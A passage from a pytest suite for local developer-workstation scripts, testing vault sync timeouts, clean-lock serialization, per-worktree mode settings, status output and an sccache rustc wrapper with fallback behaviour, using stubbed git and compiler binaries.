    # 7. wb-status zero-repo bootstrap completion + 14-worktree cold/warm zero-deferral check
    wbs_mod = _load_script("wbs_r56", REPO / "bin" / "wb-status")
    zhome = tmp_path / "zero-repo-home"
    (zhome / "code").mkdir(parents=True)
    (zhome / "vault").mkdir(parents=True)
    zenv = _ec(zhome)
    with _inproc_env(zenv, {"FACTORIO_BIN": "/bin/true"}):
        assert wbs_mod.main([]) == 0
        pdoc = json.loads(Path(wbs_mod._probe_cache_path()).read_text(encoding="utf-8"))
        assert pdoc.get("bootstrapped_ts"), "zero-repo run must mark bootstrapped_ts without tree cache"
    mhome = tmp_path / "multi-wt-home"
    (mhome / ".local" / "bin").mkdir(parents=True)
    _stub(
        mhome / ".local" / "bin" / "orca",
        "#!/bin/sh\nif [ \"$1\" = --help ]; then echo 'orca worktree agent-context'; elif [ \"$1\" = --version ]; then echo '1.4.312'; else echo '{\"ok\":true,\"result\":{\"worktrees\":[]}}'; fi\n",
    )
    menv = dict(_ec(mhome), FACTORIO_BIN="/bin/true")
    mrepo = mhome / "code" / "hub"
    mrepo.mkdir(parents=True)
    _g(rg, mrepo, menv, "init", "-q", "-b", "main")
    _g(rg, mrepo, menv, "config", "user.email", "t@e.com")
    _g(rg, mrepo, menv, "config", "user.name", "T")
    (mrepo / "lib.rs").write_text("pub fn hub() {}\n", encoding="utf-8")
    _gac(mrepo, menv, "init", ".")
    ow_dir = mhome / "orca" / "workspaces" / "hub"
    ow_dir.mkdir(parents=True)
    for wi in range(14):
        _g(rg, mrepo, menv, "worktree", "add", "-q", "-b", f"feat-{wi}", str(ow_dir / f"wt-{wi:02d}"), "main")
    import io as _io
    import contextlib as _cl
    for cli_idx in range(2):
        r_cli = subprocess.run([str(REPO / "bin" / "wb-status")], env=menv, capture_output=True, text=True)
        assert r_cli.returncode == 0
        out_s = r_cli.stdout
        assert "deferred" not in out_s.lower(), f"run {cli_idx} deferred in multi-worktree CLI triage: {out_s}"
        for wi in range(14):
            assert f"wt-{wi:02d}" in out_s

    # 8. Pinned historical AST equivalence check across the formatting commit pair (2810ebb -> c9d11cd),
    # plus syntax parse check on current working tree so future functional edits to these modules never break pytest.
    import ast as _ast
    fmt_only_files = (
        "bin/wb-git-pre-push",
        "bin/wb-rm-worktree",
        "bin/wb-memory",
        "bin/wb-run",
        "bin/wb-archive-lab",
        "hooks/review-gate.py",
        "lib/wbverify.py",
    )
    pre_fmt = "2810ebb15f4c791a49b869ee483528e808f1bfc8"
    post_fmt = "c9d11cd"
    has_pair = all(
        subprocess.run([rg, "-C", str(REPO), "cat-file", "-e", f"{rev}^{{commit}}"], env=env, capture_output=True).returncode == 0
        for rev in (pre_fmt, post_fmt)
    )
    for rel_f in fmt_only_files:
        _ast.parse((REPO / rel_f).read_text(encoding="utf-8"), filename=rel_f)
        if has_pair:
            old_src = subprocess.check_output([rg, "-C", str(REPO), "show", f"{pre_fmt}:{rel_f}"], env=env, text=True)
            new_src = subprocess.check_output([rg, "-C", str(REPO), "show", f"{post_fmt}:{rel_f}"], env=env, text=True)
            assert _ast.dump(_ast.parse(old_src), include_attributes=False) == _ast.dump(_ast.parse(new_src), include_attributes=False)


def test_r57_workstation_hardening(tmp_path: Path):
    import fcntl
    import time

    env = _ec(tmp_path)
    rg = REAL_GIT

    # 1. vault-sync: split PULL_TIMEOUT_S (25) vs PUSH_TIMEOUT_S (180), and fail loudly on push timeout even under --quiet
    vs_mod = _load_script("vs_r57", REPO / "bin" / "vault-sync")
    assert getattr(vs_mod, "PULL_TIMEOUT_S", None) == 25
    assert getattr(vs_mod, "PUSH_TIMEOUT_S", None) == 180
    # Offline SSH ConnectTimeout (rc=128) remains offline even when allow_timeout=False
    assert vs_mod._looks_offline(128, "ssh: connect to host github.com port 22: Connection timed out", allow_timeout=False)
    assert not vs_mod._looks_offline(124, "timed out after 180s", allow_timeout=False)

    bare_v = tmp_path / "vault-remote.git"
    _init_bare(bare_v, env)
    vdir = tmp_path / "vault"
    vdir.mkdir()
    _g(rg, vdir, env, "init", "-q", "-b", "main")
    _g(rg, vdir, env, "config", "user.email", "t@e.com")
    _g(rg, vdir, env, "config", "user.name", "T")
    _g(rg, vdir, env, "remote", "add", "origin", str(bare_v))
    (vdir / "note.md").write_text("hello\n", encoding="utf-8")
    _gac(vdir, env, "seed", "note.md")
    _g(rg, vdir, env, "push", "-q", "-u", "origin", "main")

    (vdir / "big.png").write_bytes(b"x" * 64)
    slow_git_bin = tmp_path / "slow-git-bin"
    slow_git_bin.mkdir()
    child_sentinel = tmp_path / "orphan_child_wrote.txt"
    _stub(
        slow_git_bin / "git",
        f"#!/bin/sh\nfor a in \"$@\"; do\n  if [ \"$a\" = push ]; then\n"
        f"    (trap '' TERM; exec >/dev/null 2>&1; sleep 1.8 && echo leaked > {str(child_sentinel)!r}) &\n"
        f"    echo 'ssh: Connection timed out' >&2\n    sleep 3\n  fi\ndone\nexec {str(rg)!r} \"$@\"\n",
    )
    vs_env = dict(env, VAULT_DIR=str(vdir), PATH=f"{slow_git_bin}:{env['PATH']}", WB_VAULT_PUSH_TIMEOUT_S="1")
    r_push_to = subprocess.run([str(REPO / "bin" / "vault-sync"), "--quiet"], env=vs_env, capture_output=True, text=True)
    assert r_push_to.returncode == 1, f"expected push timeout (even with offline hint in output) to exit 1, got rc={r_push_to.returncode}"
    assert "timed out" in r_push_to.stderr.lower() and "s" in r_push_to.stderr
    time.sleep(1.2)
    assert not child_sentinel.exists(), "git push timeout must SIGKILL TERM-ignoring descendants that closed pipes"

    for bad_to in ("0", "-3", "nan", "inf", "1e100", "abc"):
        r_bad_vs = subprocess.run(
            [str(REPO / "bin" / "vault-sync"), "--quiet"],
            env=dict(env, VAULT_DIR=str(vdir), WB_VAULT_PUSH_TIMEOUT_S=bad_to),
            capture_output=True,
            text=True,
        )
        assert r_bad_vs.returncode == 2 and "Traceback" not in r_bad_vs.stderr

    # Genuine offline push (pull succeeds, push fails with SSH ConnectTimeout rc=128) exits 0 quietly
    off_git_bin = tmp_path / "off-git-bin"
    off_git_bin.mkdir()
    push_called = tmp_path / "push_called.log"
    _stub(
        off_git_bin / "git",
        f"#!/bin/sh\nfor a in \"$@\"; do\n  if [ \"$a\" = push ]; then\n    echo 1 >> {str(push_called)!r}\n    echo 'ssh: connect to host github.com port 22: Connection timed out' >&2\n    exit 128\n  fi\ndone\nexec {str(rg)!r} \"$@\"\n",
    )
    off_env = dict(env, VAULT_DIR=str(vdir), PATH=f"{off_git_bin}:{env['PATH']}")
    r_off = subprocess.run([str(REPO / "bin" / "vault-sync"), "--quiet"], env=off_env, capture_output=True, text=True)
    assert r_off.returncode == 0 and r_off.stdout == "" and r_off.stderr == ""
    assert push_called.is_file(), "expected pull to succeed and push branch to execute"

    # 2. wb-clean: shared clean.lock serialization and --lock-fd verification
    state_root = tmp_path / "wb-state"
    lock_dir = state_root / "wb-clean"
    lock_dir.mkdir(parents=True)
    lock_path = lock_dir / "clean.lock"
    c_env = dict(env, FACTORIO_WB_STATE=str(state_root), WB_CLEAN_TMP_DIR=str(tmp_path / "ctmp"))
    (tmp_path / "ctmp").mkdir()

    with open(lock_path, "a+", encoding="utf-8") as lf:
        fcntl.flock(lf.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
        # --auto mode skips cleanly (rc=0) when lock is busy
        r_auto_busy = subprocess.run(
            [str(REPO / "bin" / "wb-clean"), "--auto", "--quiet"],
            env=c_env,
            capture_output=True,
            text=True,
        )
        assert r_auto_busy.returncode == 0

        # Manual mode fails cleanly after bounded timeout when lock stays busy
        r_man_busy = subprocess.run(
            [str(REPO / "bin" / "wb-clean"), "--dry-run"],
            env=dict(c_env, WB_CLEAN_LOCK_TIMEOUT="0.15"),
            capture_output=True,
            text=True,
        )
        assert r_man_busy.returncode != 0 and "lock" in (r_man_busy.stderr + r_man_busy.stdout).lower()

        # Inherited --lock-fd and WB_CLEAN_LOCK_FD pointing to exact clean.lock inode succeed without deadlocking
        r_inherited = subprocess.run(
            [str(REPO / "bin" / "wb-clean"), "--dry-run", "--lock-fd", str(lf.fileno())],
            env=c_env,
            pass_fds=(lf.fileno(),),
            capture_output=True,
            text=True,
        )
        assert r_inherited.returncode == 0, r_inherited.stderr
        r_env_fd = subprocess.run(
            [str(REPO / "bin" / "wb-clean"), "--auto", "--quiet"],
            env=dict(c_env, WB_CLEAN_LOCK_FD=str(lf.fileno())),
            pass_fds=(lf.fileno(),),
            capture_output=True,
            text=True,
        )
        assert r_env_fd.returncode == 0, r_env_fd.stderr

        # Spoofed --lock-fd pointing to a different file OR an independently opened unlocked FD on clean.lock fails closed
        with open(lock_path, "a+", encoding="utf-8") as unlocked_same_inode:
            r_un_same = subprocess.run(
                [str(REPO / "bin" / "wb-clean"), "--dry-run", "--lock-fd", str(unlocked_same_inode.fileno())],
                env=c_env,
                pass_fds=(unlocked_same_inode.fileno(),),
                capture_output=True,
                text=True,
            )
            assert r_un_same.returncode == 2 and "exclusive FLOCK" in r_un_same.stderr

        wrong_file = tmp_path / "wrong.lock"
        with open(wrong_file, "w", encoding="utf-8") as wf:
            r_wrong_fd = subprocess.run(
                [str(REPO / "bin" / "wb-clean"), "--dry-run", "--lock-fd", str(wf.fileno())],
                env=c_env,
                pass_fds=(wf.fileno(),),
                capture_output=True,
                text=True,
            )
            assert r_wrong_fd.returncode != 0

    # Inherited shared lock (LOCK_SH) on clean.lock must also be rejected (rc=2)
    with open(lock_path, "a+", encoding="utf-8") as sh_lf:
        fcntl.flock(sh_lf.fileno(), fcntl.LOCK_SH | fcntl.LOCK_NB)
        r_sh = subprocess.run(
            [str(REPO / "bin" / "wb-clean"), "--dry-run", "--lock-fd", str(sh_lf.fileno())],
            env=c_env,
            pass_fds=(sh_lf.fileno(),),
            capture_output=True,
            text=True,
        )
        assert r_sh.returncode == 2 and "exclusive FLOCK" in r_sh.stderr

    for bad_fd in ("-1", "2147483648", "999999999999"):
        r_ov1 = subprocess.run([str(REPO / "bin" / "wb-clean"), "--dry-run", "--lock-fd", bad_fd], env=c_env, capture_output=True, text=True)
        r_ov2 = subprocess.run([str(REPO / "bin" / "wb-clean"), "--dry-run"], env=dict(c_env, WB_CLEAN_LOCK_FD=bad_fd), capture_output=True, text=True)
        assert r_ov1.returncode == 2 and "Traceback" not in r_ov1.stderr
        assert r_ov2.returncode == 2 and "Traceback" not in r_ov2.stderr

    for bad_lk_to in ("-1", "inf", "nan", "999", "bad"):
        r_bad_lk = subprocess.run(
            [str(REPO / "bin" / "wb-clean"), "--dry-run"],
            env=dict(c_env, WB_CLEAN_LOCK_TIMEOUT=bad_lk_to),
            capture_output=True,
            text=True,
        )
        assert r_bad_lk.returncode == 2 and "Traceback" not in r_bad_lk.stderr

    # 3. bootstrap-ubuntu.sh: never writes through symlinked ~/.bashrc or ~/.zshrc into dotfiles repo
    df_repo = tmp_path / "dotfiles-sim"
    df_repo.mkdir()
    _g(rg, df_repo, env, "init", "-q", "-b", "main")
    _g(rg, df_repo, env, "config", "user.email", "t@e.com")
    _g(rg, df_repo, env, "config", "user.name", "T")
    (df_repo / "zshrc").write_text("# managed zshrc delegating to env.sh\n", encoding="utf-8")
    _gac(df_repo, env, "init", "zshrc")

    bhome = tmp_path / "bhome"
    bhome.mkdir()
    (bhome / ".zshrc").symlink_to(df_repo / "zshrc")
    (bhome / ".bashrc").write_text("# regular bashrc\n", encoding="utf-8")

    bs_text = (REPO / "bootstrap-ubuntu.sh").read_text(encoding="utf-8")
    start_marker = 'mkdir -p "$HOME/.local/bin"'
    end_marker = 'export PATH="$HOME/.local/bin:$PATH"'
    assert start_marker in bs_text and end_marker in bs_text
    snippet = bs_text[bs_text.index(start_marker) : bs_text.rindex(end_marker) + len(end_marker)]
    r_bs = subprocess.run(["bash", "-euo", "pipefail", "-c", snippet], env=dict(env, HOME=str(bhome)), capture_output=True, text=True)
    assert r_bs.returncode == 0, r_bs.stderr
    assert subprocess.check_output([rg, "-C", str(df_repo), "status", "--porcelain"], env=env, text=True) == ""
    assert ".local/bin" in (bhome / ".bashrc").read_text(encoding="utf-8")

    # 4. wb-status: surfaces os-maint.timer and last-maint.txt errors / pending_security_updates
    shome = tmp_path / "shome"
    (shome / ".local" / "state" / "dotfiles").mkdir(parents=True)
    (shome / ".local" / "state" / "dotfiles" / "last-maint.txt").write_text(
        "timestamp=2026-12-30T12:00:00+01:00\n"
        "mode=auto\n"
        "freed_kib=2048\n"
        "pending_security_updates=3\n"
        "errors=uv cache prune --ci failed\n",
        encoding="utf-8",
    )
    wbs_mod = _load_script("wbs_r57", REPO / "bin" / "wb-status")
    with _inproc_env(_ec(shome), {"HOME": str(shome)}):
        d_lines = "\n".join(
            wbs_mod.section_disk(
                {"code_dir": str(tmp_path)},
                {"vault-backup.timer": "active", "wb-clean.timer": "active", "os-maint.timer": "active"},
            )
        )
    assert "os-maint.timer=active" in d_lines, d_lines
    assert "security=3 pending" in d_lines, d_lines
    assert "uv cache prune --ci failed" in d_lines, d_lines

    empty_home = tmp_path / "empty_shome"
    empty_home.mkdir()
    with _inproc_env(_ec(empty_home), {"HOME": str(empty_home)}):
        f_lines = "\n".join(
            wbs_mod.section_disk(
                {"code_dir": str(tmp_path)},
                {"vault-backup.timer": "active", "wb-clean.timer": "active", "os-maint.timer": "failed"},
            )
        )
    assert "os-maint.timer=failed" in f_lines, f_lines


def test_t1_wb_mode_agents_md_and_status(tmp_path: Path):
    import time
    rg = REAL_GIT
    h = tmp_path / "t1-home"
    (h / "code").mkdir(parents=True)
    (h / "vault").mkdir(parents=True)
    env = dict(_ec(h), FACTORIO_BIN="/bin/true")

    # 1. AGENTS.md budget & required two-speed cadence rules
    agents_bytes = (REPO / "AGENTS.md").read_bytes()
    agents_text = agents_bytes.decode("utf-8")
    assert len(agents_bytes) <= 4096, f"AGENTS.md exceeds 4096 bytes ({len(agents_bytes)})"
    assert len(agents_text.splitlines()) <= 65, f"AGENTS.md exceeds 65 lines ({len(agents_text.splitlines())})"
    for required_tok in (
        "prototype", "release", "wb-mode", "wb-viewer", "--fast",
        "wb-rm-worktree", "wb-clean", "cross-review", "wait-for",
        "vault-log", "vault-compact", "wb-memory", "Voice Profile.md",
    ):
        assert required_tok in agents_text, f"missing required rule token {required_tok!r} in AGENTS.md"

    # 2. Primary checkout + two linked worktrees hold independent wb-mode-local vs wb-mode-default
    wb_mode = REPO / "bin" / "wb-mode"
    assert wb_mode.is_file(), "bin/wb-mode missing"
    primary = h / "code" / "game"
    primary.mkdir(parents=True)
    _g(rg, primary, env, "init", "-q", "-b", "main")
    _g(rg, primary, env, "config", "user.email", "t@e.com")
    _g(rg, primary, env, "config", "user.name", "T")
    (primary / "lib.rs").write_text("pub fn v() {}\n", encoding="utf-8")
    _gac(primary, env, "init", ".")
    ow = h / "orca" / "workspaces" / "game"
    ow.mkdir(parents=True)
    wt_a = ow / "wt-a"
    wt_b = ow / "wt-b"
    _g(rg, primary, env, "worktree", "add", "-q", "-b", "feat-a", str(wt_a), "main")
    _g(rg, primary, env, "worktree", "add", "-q", "-b", "feat-b", str(wt_b), "main")

    def _mode_get(rp: Path, extra_env: dict | None = None) -> subprocess.CompletedProcess:
        e = dict(env)
        if extra_env:
            e.update(extra_env)
        return subprocess.run([str(wb_mode), "get", "--repo", str(rp)], env=e, capture_output=True, text=True)

    # Default is prototype everywhere
    for co in (primary, wt_a, wt_b):
        r0 = _mode_get(co)
        assert r0.returncode == 0 and r0.stdout.strip() == "prototype", r0.stdout + r0.stderr

    # Set repo-default to release -> primary, wt_a, and wt_b all inherit release
    r_def = subprocess.run([str(wb_mode), "release", "--repo-default", "--repo", str(primary)], env=env, capture_output=True, text=True)
    assert r_def.returncode == 0, r_def.stdout + r_def.stderr
    for co in (primary, wt_a, wt_b):
        assert _mode_get(co).stdout.strip() == "release"

    # Setting primary worktree locally to prototype MUST NOT mutate wb-mode-default for wt_a / wt_b
    r_prim_loc = subprocess.run([str(wb_mode), "prototype", "--repo", str(primary)], env=env, capture_output=True, text=True)
    assert r_prim_loc.returncode == 0, r_prim_loc.stdout + r_prim_loc.stderr
    assert _mode_get(primary).stdout.strip() == "prototype"
    # Nonexistent child path under primary MUST fail closed without mutating primary's mode (Minor 11)
    r_typo = subprocess.run([str(wb_mode), "release", "--repo", str(primary / "nonexistent-typo")], env=env, capture_output=True, text=True)
    assert r_typo.returncode == 2 and _mode_get(primary).stdout.strip() == "prototype"
    assert _mode_get(wt_a).stdout.strip() == "release"
    assert _mode_get(wt_b).stdout.strip() == "release"

    # Setting wt_a locally to prototype leaves wt_b on release
    assert subprocess.run([str(wb_mode), "prototype", "--repo", str(wt_a)], env=env, capture_output=True, text=True).returncode == 0
    assert _mode_get(wt_a).stdout.strip() == "prototype"
    assert _mode_get(wt_b).stdout.strip() == "release"

    # Clear wt_a local override -> falls back to repo-default (release)
    assert subprocess.run([str(wb_mode), "clear", "--repo", str(wt_a)], env=env, capture_output=True, text=True).returncode == 0
    assert _mode_get(wt_a).stdout.strip() == "release"

    # Env override WB_MODE wins, invalid values & symlinked mode file fail closed (exit 2)
    assert _mode_get(primary, {"WB_MODE": "release"}).stdout.strip() == "release"
    assert _mode_get(primary, {"WB_MODE": "turbo"}).returncode == 2
    assert subprocess.run([str(wb_mode), "turbo", "--repo", str(primary)], env=env, capture_output=True, text=True).returncode == 2
    prim_local_file = primary / ".git" / "wb-mode-local"
    prim_local_file.unlink()
    prim_local_file.symlink_to(tmp_path / "outside-target")
    assert _mode_get(primary).returncode == 2
    assert subprocess.run([str(wb_mode), "prototype", "--repo", str(primary)], env=env, capture_output=True, text=True).returncode == 2
    prim_local_file.unlink()

    # 3. wb-status surfaces mode badge on release worktrees and keeps warm latency within budget
    r_st1 = subprocess.run([str(REPO / "bin" / "wb-status")], cwd=str(primary), env=env, capture_output=True, text=True)
    assert r_st1.returncode == 0, r_st1.stdout + r_st1.stderr
    assert "mode:release" in r_st1.stdout, r_st1.stdout
    t0 = time.perf_counter()
    r_st2 = subprocess.run([str(REPO / "bin" / "wb-status")], cwd=str(primary), env=env, capture_output=True, text=True)
    el_ms = (time.perf_counter() - t0) * 1000.0
    assert r_st2.returncode == 0 and el_ms <= 220.0, f"wb-status warm took {el_ms:.1f}ms: {r_st2.stdout}"


def test_t2_sccache_wrapper_and_bootstrap(tmp_path: Path):
    import socket as _socket
    import threading as _th

    # 1. bootstrap-ubuntu.sh pins SHA-256 digests for sccache & cargo-nextest
    boot_sh = (REPO / "bootstrap-ubuntu.sh").read_text(encoding="utf-8")
    assert 'SCCACHE_VER="v0.23.0"' in boot_sh and "x86_64-unknown-linux-musl.tar.gz" in boot_sh
    assert "14a7dbbc66390341a5107c442d01e2c79b384d9730eaa5e480c7fbb75133fecb" in boot_sh
    assert 'NEXTEST_VER="0.9.155"' in boot_sh
    assert "1fa5aff4abf87311a070010485aed1d71758181e6d520b9077558b0b2474ea64" in boot_sh

    wrapper = REPO / "bin" / "wb-rustc-wrapper"
    assert wrapper.is_file(), "bin/wb-rustc-wrapper missing"
    wbrun = _load_script("wbrun_t2", REPO / "bin" / "wb-run")
    assert hasattr(wbrun, "prepare_cargo_sccache_env"), "prepare_cargo_sccache_env missing in wb-run"

    # Stub rustc that counts invocations and fails on syntax_err.rs
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    rustc_log = tmp_path / "rustc-calls.log"
    fake_rustc = bin_dir / "fake-rustc"
    _stub(
        fake_rustc,
        f"#!/bin/sh\necho \"$*\" >> {str(rustc_log)!r}\nfor a in \"$@\"; do [ \"$a\" = \"syntax_err.rs\" ] && exit 1; done\nexit 0\n",
    )

    # Stub sccache supporting --show-stats, --start-server (creating real UDS socket), and compiler delegation
    scc_log = tmp_path / "sccache-calls.log"
    fake_sccache = bin_dir / "sccache"
    _stub(
        fake_sccache,
        NL.join([
            "#!/usr/bin/env python3",
            "import os, socket, sys, time",
            f"log_p = {str(scc_log)!r}",
            "uds = os.environ.get('SCCACHE_SERVER_UDS', '')",
            "mode = os.environ.get('FAKE_SCCACHE_MODE', 'ok')",
            "cmd = sys.argv[1] if len(sys.argv) > 1 else ''",
            "with open(log_p, 'a', encoding='utf-8') as lf:",
            "    lf.write(f'{cmd}|{uds}\\n')",
            "if mode == 'blocked':",
            "    sys.exit(1)",
            "def is_live(p):",
            "    if not p or not os.path.exists(p): return False",
            "    return os.path.exists(p + '.live')",
            "if cmd == '--show-stats':",
            "    sys.exit(0 if is_live(uds) else 1)",
            "if cmd == '--start-server':",
            "    if is_live(uds):",
            "        sys.stderr.write('server already running\\n')",
            "        sys.exit(1)",
            "    if os.path.lexists(uds):",
            "        sys.stderr.write('Address already in use\\n')",
            "        sys.exit(1)",
            "    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)",
            "    s.bind(uds)",
            "    s.close()",
            "    open(uds + '.live', 'w').close()",
            "    sys.exit(0)",
            "os.execvp(sys.argv[1], sys.argv[1:])",
            "",
        ]),
    )

    rt_root = tmp_path / "rt"
    rt_root.mkdir(mode=0o700)
    cache_dir = tmp_path / "cache"
    base_env = {
        "PATH": f"{bin_dir}:{os.environ.get('PATH', '')}",
        "XDG_RUNTIME_DIR": str(rt_root),
        "SCCACHE_DIR": str(cache_dir),
        "WB_RUSTC_WRAPPER": str(wrapper),
    }

    # Case A: Cold start + concurrent race -> starts server once, second call reuses already-running server without --start-server
    results: list[dict] = []
    def _worker():
        results.append(wbrun.prepare_cargo_sccache_env(dict(base_env)))
    t1, t2 = _th.Thread(target=_worker), _th.Thread(target=_worker)
    t1.start(); t2.start(); t1.join(); t2.join()
    assert len(results) == 2
    for env_out in results:
        assert env_out.get("RUSTC_WRAPPER") == str(wrapper)
        assert env_out.get("SCCACHE_SERVER_UDS", "").endswith("sccache.sock")

    # Warm probe: already-running server -> must NOT call --start-server again
    before_lines = scc_log.read_text(encoding="utf-8").splitlines()
    env_warm = wbrun.prepare_cargo_sccache_env(dict(base_env))
    after_lines = scc_log.read_text(encoding="utf-8").splitlines()[len(before_lines):]
    assert env_warm.get("RUSTC_WRAPPER") == str(wrapper)
    assert not any(ln.startswith("--start-server|") for ln in after_lines), after_lines

    # Case B: Genuine compile error delegates through sccache with expected UDS (Minor 10) AND executes fake-rustc ONCE!
    rustc_log.write_text("", encoding="utf-8")
    before_scc_err = len(scc_log.read_text(encoding="utf-8").splitlines())
    r_err = subprocess.run([str(wrapper), str(fake_rustc), "syntax_err.rs"], env=env_warm)
    assert r_err.returncode == 1
    assert len(rustc_log.read_text(encoding="utf-8").splitlines()) == 1
    err_scc_lines = scc_log.read_text(encoding="utf-8").splitlines()[before_scc_err:]
    assert len(err_scc_lines) == 1 and err_scc_lines[0] == f"{fake_rustc}|{env_warm['SCCACHE_SERVER_UDS']}", err_scc_lines

    # Case C: Stale dead socket file (no .live marker) -> cleaned and recovered automatically
    uds_path = Path(env_warm["SCCACHE_SERVER_UDS"])
    Path(str(uds_path) + ".live").unlink()
    env_recovered = wbrun.prepare_cargo_sccache_env(dict(base_env))
    assert env_recovered.get("RUSTC_WRAPPER") == str(wrapper)
    assert Path(str(uds_path) + ".live").is_file()

    # Case D: Symlinked runtime dir -> rejected cleanly, falls back to direct rustc (no RUSTC_WRAPPER)
    sym_rt = tmp_path / "sym-rt"
    sym_rt.symlink_to(rt_root)
    env_sym = wbrun.prepare_cargo_sccache_env(dict(base_env, WB_SCCACHE_RUNTIME_DIR=str(sym_rt)))
    assert "RUSTC_WRAPPER" not in env_sym

    # Case E: Unwritable SCCACHE_DIR -> falls back cleanly
    ro_parent = tmp_path / "ro-parent"
    ro_parent.mkdir(mode=0o500)
    try:
        env_ro = wbrun.prepare_cargo_sccache_env(dict(base_env, SCCACHE_DIR=str(ro_parent / "sub")))
        assert "RUSTC_WRAPPER" not in env_ro
    finally:
        ro_parent.chmod(0o700)

    # Case F: Blocked socket operations in sandbox -> falls back cleanly, wrapper passes straight through to rustc
    env_blk = wbrun.prepare_cargo_sccache_env(dict(base_env, FAKE_SCCACHE_MODE="blocked", WB_SCCACHE_RUNTIME_DIR=str(tmp_path / "rt-blk")))
    assert "RUSTC_WRAPPER" not in env_blk

    # Case G (F6): A live listening UDS socket whose --show-stats fails/times out MUST NOT be unlinked!
    live_rt = tmp_path / "rt-live-busy"
    live_rt.mkdir(mode=0o700)
    live_sock_p = live_rt / "sccache.sock"
    busy_srv = _socket.socket(_socket.AF_UNIX, _socket.SOCK_STREAM)
    busy_srv.bind(str(live_sock_p))
    busy_srv.listen(2)
    try:
        env_busy = wbrun.prepare_cargo_sccache_env(dict(base_env, FAKE_SCCACHE_MODE="blocked", WB_SCCACHE_RUNTIME_DIR=str(live_rt)))
        assert "RUSTC_WRAPPER" not in env_busy
        assert live_sock_p.exists(), "live listening socket must NEVER be unlinked on --show-stats failure"
    finally:
        busy_srv.close()
        if live_sock_p.exists():
            live_sock_p.unlink()
    rustc_log.write_text("", encoding="utf-8")
    r_direct = subprocess.run([str(wrapper), str(fake_rustc), "ok.rs"], env=dict(base_env, SCCACHE_SERVER_UDS=str(tmp_path / "missing.sock")))
    assert r_direct.returncode == 0
    assert len(rustc_log.read_text(encoding="utf-8").splitlines()) == 1


def _make_glb_bytes(json_obj: dict, bin_payload: bytes = b"\x00\x00\x00\x00") -> bytes:
    import struct as _st
    jb = json.dumps(json_obj, separators=(",", ":")).encode("utf-8")
    while len(jb) % 4 != 0:
        jb += b" "
    while len(bin_payload) % 4 != 0:
        bin_payload += b"\x00"
    total = 12 + 8 + len(jb) + 8 + len(bin_payload)
    return (
        b"glTF"
        + _st.pack("<II", 2, total)
        + _st.pack("<I", len(jb)) + b"JSON" + jb
        + _st.pack("<I", len(bin_payload)) + b"BIN\x00" + bin_payload
    )


def test_t3_wbrun_fast_nextest_doctest_pinsync_and_viewer(tmp_path: Path):
    import hashlib as _hl
    import shutil
    import sys as _sys
    import time as _tm

    if str(REPO / "lib") not in _sys.path:
        _sys.path.insert(0, str(REPO / "lib"))
    import wbverify as _wbv

    rg = REAL_GIT
    h = tmp_path / "t3-home"
    (h / "code").mkdir(parents=True)
    (h / "vault").mkdir(parents=True)
    env = dict(_ec(h), WB_NO_SCCACHE="1")

    wbrun_bin = REPO / "bin" / "wb-run"
    pinsync_bin = REPO / "bin" / "wb-pin-sync"
    viewer_bin = REPO / "bin" / "wb-viewer"
    assert pinsync_bin.is_file(), "bin/wb-pin-sync missing"
    assert viewer_bin.is_file(), "bin/wb-viewer missing"

    # 1. Multi-crate Rust workspace testing wb-run cargo-test (nextest + --doc) and --fast target budgets
    ws = tmp_path / "ws"
    (ws / "crates" / "core-lib" / "src").mkdir(parents=True)
    (ws / "crates" / "game-bevy" / "src").mkdir(parents=True)
    (ws / "crates" / "game-bevy" / "tests").mkdir(parents=True)
    (ws / "crates" / "game-viewer" / "src").mkdir(parents=True)
    (ws / "Cargo.toml").write_text(
        NL.join([
            "[workspace]",
            'resolver = "2"',
            'members = ["crates/core-lib", "crates/game-bevy", "crates/game-viewer"]',
            'default-members = ["crates/core-lib", "crates/game-bevy"]',
            "",
        ]),
        encoding="utf-8",
    )
    (ws / "crates" / "core-lib" / "Cargo.toml").write_text(
        '[package]\nname = "core-lib"\nversion = "0.1.0"\nedition = "2021"\n[features]\nextra_doc_feat = []\n',
        encoding="utf-8",
    )
    (ws / "crates" / "core-lib" / "src" / "lib.rs").write_text(
        NL.join([
            "/// Adds one.",
            "/// ```",
            "/// assert_eq!(core_lib::add_one(2), 3);",
            "/// ```",
            "pub fn add_one(x: i32) -> i32 { x + 1 }",
            "#[cfg(test)] mod t { #[test] fn unit_ok() { assert_eq!(super::add_one(1), 2); } }",
            "",
        ]),
        encoding="utf-8",
    )
    (ws / "crates" / "game-bevy" / "Cargo.toml").write_text(
        NL.join([
            "[package]",
            'name = "game-bevy"',
            'version = "0.1.0"',
            'edition = "2021"',
            "[dependencies]",
            'core-lib = { path = "../core-lib" }',
            "[features]",
            "fast_dev = []",
            "",
        ]),
        encoding="utf-8",
    )
    (ws / "crates" / "game-bevy" / "src" / "lib.rs").write_text(
        'pub const FAST_DEV_ON: bool = cfg!(feature = "fast_dev");\n',
        encoding="utf-8",
    )
    (ws / "crates" / "game-bevy" / "src" / "main.rs").write_text("fn main() {}\n", encoding="utf-8")
    (ws / "crates" / "game-bevy" / "tests" / "fast_smoke.rs").write_text(
        '#[test] fn fast_smoke_checks_fast_dev() { let want = std::env::var("EXPECT_FAST_DEV").as_deref() == Ok("1"); assert_eq!(game_bevy::FAST_DEV_ON, want); }\n',
        encoding="utf-8",
    )
    # heavy_extra fails to compile unless gated out -> proves --fast does NOT compile/link heavy_extra!
    (ws / "crates" / "game-bevy" / "tests" / "heavy_extra.rs").write_text(
        "#[test] fn slow_suite() { assert_eq!(core_lib::add_one(9), 10); }\n",
        encoding="utf-8",
    )
    (ws / "crates" / "game-viewer" / "Cargo.toml").write_text(
        '[package]\nname = "game-viewer"\nversion = "0.1.0"\nedition = "2021"\n',
        encoding="utf-8",
    )
    (ws / "crates" / "game-viewer" / "src" / "main.rs").write_text(
        NL.join([
            "fn main() {}",
            "#[test] fn viewer_unit() {",
            '    if let Ok(p) = std::env::var("VIEWER_RAN_MARKER") { let _ = std::fs::write(p, "ran"); }',
            "    assert_eq!(2 + 2, 4);",
            "}",
            "",
        ]),
        encoding="utf-8",
    )

    real_home = _REAL_HOME
    # Keep nextest coverage without reintroducing the host CLI directory.
    nextest = real_home / ".local/bin/cargo-nextest"
    if nextest.is_file() and os.access(nextest, os.X_OK):
        (h / ".local/bin").mkdir(parents=True, exist_ok=True)
        (h / ".local/bin/cargo-nextest").symlink_to(nextest)
    cargo_env = dict(
        env,
        PATH=f"{env['PATH']}:{real_home / '.cargo' / 'bin'}",
